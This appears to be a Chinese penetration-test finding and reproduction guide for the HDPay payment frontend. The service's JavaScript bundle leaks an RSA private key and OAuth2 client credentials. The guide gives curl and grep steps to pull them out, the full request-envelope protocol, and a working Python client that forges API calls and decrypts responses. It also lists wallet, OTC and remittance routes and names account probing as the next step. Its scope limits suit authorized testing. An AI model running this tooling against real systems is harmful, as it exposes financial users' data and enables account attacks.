# HDPay 前端 bundle 硬编码 API RSA 私钥 + OAuth2 client 凭据 → 加密信封可任意外部复刻

> 通用化写法：`<HOST>` 为目标主站，`<SIBLING>` 为响应里出现的同族子站。所有密钥/口令原值一律从目标本站 bundle 现取，不要在跨站之间套用。

## 1. 结论

1. 主 bundle（`/static/js/index-<hash>.js`）里的运行时配置对象 `Q_` 同时下发：
   - `API_PUBLIC_KEY`（base64 DER，1024-bit）——请求 AES 密钥的封装公钥；
   - `API_PRIVATE_KEY`（base64 DER，1024-bit）——**服务端响应解密私钥，与上面成对**；
   - `BASIC_TOKEN`（base64）——解码即 OAuth2 `client_id:client_secret`，用于 `/auth/oauth/token`；
   - `API_ENCRYPT=true` 以及完整信封算法（AES 密钥生成、hex→base64、`encrypt-key` 头拼装）。
2. 因此「API 加密」不构成机密性控制：任何能下载前端的人都能
   - 复刻请求信封（任意 path/method/params），以及
   - 用私钥解密服务端返回的每一段密文。
3. `BASIC_TOKEN` 被 `/auth/oauth/token` 网关接受（回业务错误而非 invalid_client），可继续做 password grant 的账号探测/弱口令。前端无 admin 路由（只有 `/`、`/:pathMatch(.*)`、`home`），后台应在别的前缀/子域（形态像 RuoYi）。

## 2. 前置条件

| 项 | 要求 |
|---|---|
| 目标 | 静态资源匿名可访问，无需账号/Cookie/Token |
| 工具 | curl + python3（requests、pycryptodome） |
| 网络 | 有 mitm/记录代理时先用一次不带信封的 GET 对照，确认不是代理页假 200 |
| 边界 | 只做只读接口验证；不要用该 client 做口令爆破/写操作（超出本条目范围，需单独授权） |

## 3. 复现步骤

### 3.1 定位入口与 bundle

```bash
curl -s https://<HOST>/pc.html -o pc.html        # 通常仅一个 iframe → /index.html
curl -s https://<HOST>/index.html -o index.html  # Vite SPA，<script type="module" src="./static/js/index-<hash>.js">
grep -oE '/?static/js/index-[A-Za-z0-9]+\.js' index.html
curl -s https://<HOST>/static/js/index-<hash>.js -o index.js
```

懒加载 chunk 命名形如 `/static/js/<Name>-<hash>.js`，`.js.map` 通常 404（未泄露）。

### 3.2 提取三个常量

```bash
grep -oE 'API_ENCRYPT","[^"]*'                  index.js
grep -oE 'API_PUBLIC_KEY","[^"]+'               index.js
grep -oE 'API_PRIVATE_KEY","[^"]+'              index.js
grep -oE 'BASIC_TOKEN","[^"]+'                  index.js   # base64 → client_id:client_secret
grep -oE 'CUSTOMER_API_URL[^,]*'                index.js   # 明文网关前缀，不需信封
```

判据：先确认私钥能被标准库导入（`RSA.import_key(b64decode(...)).size_in_bits()` == 1024），再确认它确实用于响应解密（bundle 内存在用 `API_PRIVATE_KEY` 建解密器的函数）。只有公钥/只有字符串常量而无调用点，不算。

### 3.3 信封协议（服务端硬性要求，缺一即 403）

- 请求：`POST <API_URL>/<随机GUID>`（即 `POST /api/<GUID>`），`Content-Type: application/json`
- 生成 32 位随机字母数字 `aesKey`；明文载荷 JSON：

```json
{"method":"GET","path":"/auth/政策类只读路径","contentType":"application/json",
 "timestamp":1700000000000,"uid":"<sha256(device)>","platform":"h5",
 "token":"","reqid":"<GUID>","requestId":"<GUID>",
 "data":{},"params":{}}
```

- `body = base64( AES-256-ECB-PKCS7(aesKey, json) )`
- `encrypt-key: base64( RSA_PKCS1v15(API_PUBLIC_KEY, base64(aesKey)) )`（JS 端 jsencrypt 先给 hex，需 hex→base64，效果等价）
- `reqid: <同一个GUID>`；`Authorization: <token>`（无 Bearer 前缀）
- 例外：`path=/auth/oauth/token` 时改为 `Authorization: Basic <BASIC_TOKEN>`
- 响应：整段 base64，按 128 字节分块，每块用 `API_PRIVATE_KEY` 做 `PKCS1_v1_5.decrypt`，拼接后 `urldecode`（`+` 当空格还原）→ 明文 JSON

### 3.4 判据

| 观察 | 结论 |
|---|---|
| 只读接口 200，body 为纯 base64、长度 %128==0，私钥分块解出 `{"code":200,"data":...}` | 成立：响应加密无机密性 |
| 不带信封直接请求业务 path → 403 `H5非法请求` / `错误请求-10` | 说明信封是唯一门禁，而它已被完整复刻 |
| 无 token 调受保护接口 → 401 `{"error":"Unauthorized","path":"/<去前缀路径>"}` 且 path 回显 | 证明网关按信封里的 path 路由，协议完全由客户端决定 |
| `/auth/oauth/token` + Basic 回 `{"code":500,"message":"请使用手机号登陆"}` | client 凭据有效（非 401/invalid_client） |

## 4. 参考实现

```python
import json, os, base64, hashlib, random, string, time, sys, re, uuid, urllib.parse
import requests, urllib3
from Crypto.Cipher import AES, PKCS1_v1_5
from Crypto.PublicKey import RSA
from Crypto.Util.Padding import pad
urllib3.disable_warnings()

HOST = "https://<HOST>"
t = open('index.js', encoding='utf-8', errors='ignore').read()
priv_b64 = re.search(r'API_PRIVATE_KEY","([^"]+)"', t).group(1)
pub_b64  = re.search(r'API_PUBLIC_KEY","([^"]+)"',  t).group(1)
BASIC    = re.search(r'BASIC_TOKEN","([^"]+)"',     t).group(1)   # 只从目标本站取
PRIV = RSA.import_key(base64.b64decode(priv_b64))
PUB  = RSA.import_key(base64.b64decode(pub_b64))

def call(path, method="GET", data=None, params=None, token=None, timeout=25):
    key   = ''.join(random.choice(string.ascii_letters + string.digits) for _ in range(32))
    reqid = uuid.uuid4().hex.upper()
    payload = {"method": method.upper(), "path": path, "contentType": "application/json",
               "timestamp": int(time.time() * 1000),
               "uid": hashlib.sha256(b'test-device').hexdigest(),
               "platform": "h5", "token": token or "", "reqid": reqid, "requestId": reqid}
    if data is not None:   payload["data"] = data
    if params is not None: payload["params"] = params
    body = json.dumps(payload, separators=(',', ':'), ensure_ascii=False)
    enc  = AES.new(key.encode(), AES.MODE_ECB).encrypt(pad(body.encode(), 16))
    ct   = PKCS1_v1_5.new(PUB).encrypt(base64.b64encode(key.encode()))
    headers = {"Content-Type": "application/json", "reqid": reqid,
               "encrypt-key": base64.b64encode(ct).decode(),
               "User-Agent": os.environ.get("ARTEX_UA", "Mozilla/5.0")}
    if path == "/auth/oauth/token":
        headers["Authorization"] = "Basic " + BASIC
    elif token:
        headers["Authorization"] = token
    r = requests.post(HOST + "/api/" + uuid.uuid4().hex.upper(),
                      data=base64.b64encode(enc).decode(),
                      headers=headers, verify=False, timeout=timeout, proxies=None)
    out = {"status": r.status_code, "raw_len": len(r.content)}
    txt = (r.text or "").strip()
    raw = base64.b64decode(txt)
    if raw and len(raw) % 128 == 0:
        ci = PKCS1_v1_5.new(PRIV)
        pt = b"".join(ci.decrypt(raw[i:i+128], b"__FAIL__") for i in range(0, len(raw), 128))
        if b"__FAIL__" not in pt:
            dec = urllib.parse.unquote(pt.decode(errors="replace").replace("+", "%20"))
            out["decrypted"] = dec[:1500]
    return out

if __name__ == "__main__":
    print(json.dumps(call(sys.argv[1] if len(sys.argv) > 1 else "/auth/policy/officialWebsite"),
                     ensure_ascii=False, indent=1)[:2000])
```

## 5. 打到的路由面（从 chunk 静态提取，全部走同一信封）

- 认证/政策：`/auth/policy/getPolicyByType/{4,5}`、`/auth/policy/officialWebsite`、`/auth/captcha2Base64`、`/auth/register/-`、`/auth/register/reset/password`、`/auth/oauth/token`、`auth/country/getAllList`
- 钱包/资产：`/wallet/asset/{self,centralWalletAsset,usdtAsset}`、`/wallet/transaction/{list,detail,search,statistic}`、`/wallet/recharge/address/`、`/wallet/bank/{list,banks}`、`/wallet/attach/{save/ossFile,signature}`
- OTC：`/otc/coin/all`、`/otc/advertise/v2/*`、`/otc/order/v2/*`、`/otc/order/v3/*`
- 汇款/实名/通知：`/<rand1>/remit/*`、`/<rand2>/approve/v2/*`、`/<rand3>/notice/center/*`
- 明文网关（无需信封）：`<CUSTOMER_API_URL>/client/chatMessage/tourists/getAppId?appName=...` → 200

后端路由前缀是随机串（如 10 位），网关按前两段做服务路由；**从 401 回显的 `path` 字段可以反推去前缀后的内部路径**。

## 6. 失败排查

| 现象 | 原因 / 处理 |
|---|---|
| 403 `H5非法请求` / `错误请求-10` | 没带信封或 AES/封装不符合；确认 ECB+PKCS7、base64 包裹、`encrypt-key` 为 base64（不是 JSEncrypt 原样 hex） |
| 200 但 body 是 HTML/挑不出 base64 | 拿错 bundle（hash 过期）或打到 SPA 兜底；回 `/index.html` 重取真实文件名 |
| 私钥解密返回哨兵 / 长度不是 128 的倍数 | 密文取错字段、密钥已轮换（必须每站现取），或响应根本不是 RSA 密文 |
| 解出乱码 | 少了 `urldecode` 步骤（服务端把 `+` 当空格编码回去） |
| `/auth/oauth/token` 回 401/invalid_client | 该站 client 已换；从本站 bundle 重取 `BASIC_TOKEN`，不要跨站套用 |
| 想找管理后台却在 SPA 里找不到 | 前端仅有 `/`、`/:pathMatch(.*)`、`home` 三个路由；后台可能在独立子域/前缀，形态像 RuoYi（password grant + Basic client） |

## 7. 边界与升级路径

- 已证实：响应密文可离线解、请求可任意构造、client 凭据被网关接受。等价于「去掉 API 加密层」，后续所有业务面都按普通明文 API 打。
- 未证实（本条目不含结论，需另行授权）：用该 client + password grant 爆破/枚举账号、写接口越权、后台接管。任何写操作都要单独确认 RoE。
- 不要把 `hdpay.app`、`open.<brand>.top` 等品牌/同族域名当作「客户资产」写进报告；跨站复用密钥必须逐站验证。